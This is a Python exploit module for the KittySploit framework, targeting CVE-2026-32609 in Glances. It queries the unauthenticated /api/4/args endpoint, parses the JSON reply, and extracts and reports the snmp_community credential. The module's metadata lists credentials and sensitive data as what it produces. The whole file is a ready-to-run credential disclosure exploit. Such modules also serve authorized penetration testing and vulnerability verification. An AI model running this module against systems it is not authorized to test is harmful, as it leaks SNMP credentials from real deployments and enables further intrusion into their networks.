#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-32609 — Glances /api/4/args SNMP configuration leak."""

from __future__ import annotations

import json
import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Glances CVE-2026-32609 args disclosure",
        "description": "Reads Glances args JSON including snmp_community.",
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-32609"],
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-32609"],
        "tags": ["glances", "disclosure", "cve-2026-32609", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["sensitive_data", "credentials"],
            "chain": {
                "suggested_followups": ["scanner/http/glances_cve_2026_32609_detect"],
            },
        },
    }

    def run(self):
        r = self.http_request("GET", "/api/4/args", allow_redirects=False)
        if not r or int(r.status_code or 0) != 200:
            print_error("/api/4/args failed")
            return False
        body = r.text or ""
        needed = ('"snmp_user"', '"snmp_auth"', '"conf_file"')
        if not all(n in body for n in needed):
            print_error("Expected SNMP fields missing")
            return False
        if not re.search(r'"snmp_community"\s*:\s*"[^*"]', body):
            print_error("snmp_community not disclosed")
            return False
        try:
            data = json.loads(body)
            community = data.get("snmp_community", "")
        except json.JSONDecodeError:
            community = "present"
        print_success(f"Glances leaked snmp_community ({community!r})")
        self.set_info(severity="medium", cve="CVE-2026-32609", snmp_community=str(community))
        return True